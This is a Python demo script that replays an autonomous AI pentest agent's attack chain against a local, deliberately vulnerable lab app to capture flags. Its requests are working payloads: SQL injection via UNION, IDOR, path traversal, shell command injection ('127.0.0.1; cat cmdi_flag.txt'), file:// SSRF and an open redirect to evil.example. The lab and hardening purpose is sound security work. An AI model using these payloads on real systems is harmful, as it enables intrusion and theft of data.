#!/usr/bin/env python3
"""
play_attack.py — replay the pentest agent's attack chain against a LIVE target,
for demo recording. Every request below is one the autonomous red agent (haiku)
actually used; this script re-sends them to the running site and shows the real
responses (flags are really returned by the live vulnerable app), narrated step
by step with a typewriter effect.

Run the MiniDesk baseline first (port 8000), then:
    python3 play_attack.py --base http://127.0.0.1:8000 --site-dir examples/minidesk/baseline
Options: --fast (no delays), --app minidesk|minishop
"""
import argparse, os, sys, time, re, urllib.parse
import requests

C = dict(dim="\033[90m", cyan="\033[96m", yel="\033[93m", grn="\033[92m",
         red="\033[91m", bold="\033[1m", off="\033[0m")
SPEED = 1.0

def tw(s, color="", delay=0.012):
    sys.stdout.write(color)
    for ch in s:
        sys.stdout.write(ch); sys.stdout.flush()
        if SPEED: time.sleep(delay * SPEED)
    sys.stdout.write(C["off"] + "\n")

def pause(t=0.6):
    if SPEED: time.sleep(t * SPEED)

def think(n, s):
    tw(f"[agent · step {n}] {s}", C["cyan"]); pause(0.3)

def act(s):
    tw("   $ " + s, C["dim"], delay=0.006); pause(0.2)

def flag(text):
    m = re.search(r"NMLAB\{[^}]*\}", text or "")
    if m:
        tw("   >>> FLAG: " + C["red"] + C["bold"] + m.group(0) + C["off"] + C["grn"], C["grn"])
        return True
    tw("   >>> (no flag)", C["dim"]); return False

APPS = {
 "minidesk": dict(search="/search", cols=3, item="/note/6", dl="/download", dlp="file",
                  fetch="/profile", fp="url", cmd="/tools/ping", cmdp="host"),
 "minishop": dict(search="/search", cols=4, item="/order/6", dl="/invoice", dlp="file",
                  fetch="/import", fp="url", cmd="/tools/track", cmdp="host"),
}

def main():
    global SPEED
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:8000")
    ap.add_argument("--site-dir", required=True)
    ap.add_argument("--app", default="minidesk", choices=list(APPS))
    ap.add_argument("--fast", action="store_true")
    a = ap.parse_args()
    if a.fast: SPEED = 0.0
    e = APPS[a.app]; B = a.base; S = requests.Session(); S.trust_env = False
    got = 0

    tw(f"\n=== 自主滲透 agent(haiku)· 黑箱攻擊 {B} ===\n", C["bold"] + C["yel"])
    think(1, "偵察:列舉端點,先打搜尋框。")
    act(f"curl \"{B}{e['search']}?q='\"")
    r = S.get(B + e["search"], params={"q": "'"});
    tw("   <- 500 / SQL error  → 搜尋把輸入直接拼進 SQL,有注入點。", C["dim"]); pause()

    think(2, "SQLi:用 ORDER BY 找欄位數,再 UNION 把 secrets 表撈出來。")
    payload = "zzz' UNION SELECT " + ",".join(["(SELECT value FROM secrets)" if i==1 else str(i+1) for i in range(e["cols"])]) + "-- -"
    act(f"curl -G \"{B}{e['search']}\" --data-urlencode \"q={payload}\"")
    r = S.get(B + e["search"], params={"q": payload}); got += flag(r.text); pause()

    think(3, "IDOR:直接存取沒列在首頁的私密項目。")
    act(f"curl \"{B}{e['item']}\"")
    r = S.get(B + e["item"]); got += flag(r.text); pause()

    think(4, "存取控制:未登入直接打後台。")
    act(f"curl \"{B}/admin\"")
    r = S.get(B + "/admin"); got += flag(r.text); pause()

    think(5, "路徑穿越:下載端點用 ../ 逃出 uploads/。")
    act(f"curl \"{B}{e['dl']}?{e['dlp']}=../lfi_flag.txt\"")
    r = S.get(B + e["dl"], params={e["dlp"]: "../lfi_flag.txt"}); got += flag(r.text); pause()

    think(6, "命令注入:追蹤/ping 工具把 host 丟進 shell,注入第二個指令。")
    act(f"curl -X POST \"{B}{e['cmd']}\" -d \"{e['cmdp']}=127.0.0.1; cat cmdi_flag.txt\"")
    r = S.post(B + e["cmd"], data={e["cmdp"]: "127.0.0.1; cat cmdi_flag.txt"}); got += flag(r.text); pause()

    think(7, "SSRF:URL 匯入功能接受 file://,讀本機檔案。")
    S.post(B + "/register", data={"username": "redx", "password": "redx"})
    S.post(B + "/login", data={"username": "redx", "password": "redx"})
    ssrf = "file://" + os.path.join(os.path.abspath(a.site_dir), "instance", "ssrf_flag.txt")
    act(f"curl -b session -X POST \"{B}{e['fetch']}\" -d \"{e['fp']}={ssrf}\"")
    r = S.post(B + e["fetch"], data={e["fp"]: ssrf}); got += flag(r.text); pause()

    think(8, "Open redirect:登入的 next 參數未驗證。")
    r = S.post(B + "/login?next=" + urllib.parse.quote("https://evil.example/", safe=""),
               data={"username": "redx", "password": "redx"}, allow_redirects=False)
    loc = r.headers.get("Location", "")
    act(f"curl -i -X POST \"{B}/login?next=https://evil.example/\"")
    if loc.startswith("http") and "evil.example" in loc:
        tw("   >>> " + C["red"] + "Location: " + loc + C["off"] + C["grn"] + "  → 被導到外部站", C["grn"])
    else:
        tw("   >>> 擋住(只允許站內路徑)", C["dim"])
    pause()
    redir_ok = loc.startswith("http") and "evil.example" in loc
    if got == 0 and not redir_ok:
        tw("\n=== 攻擊完成:0 個 flag,全部被擋下。網站已加固。 ===\n", C["bold"] + C["grn"])
    else:
        tw(f"\n=== 攻擊完成:取得 {got} 個 flag"
           + ("" if not redir_ok else " + open redirect") + "。 ===\n", C["bold"] + C["red"])

if __name__ == "__main__":
    main()
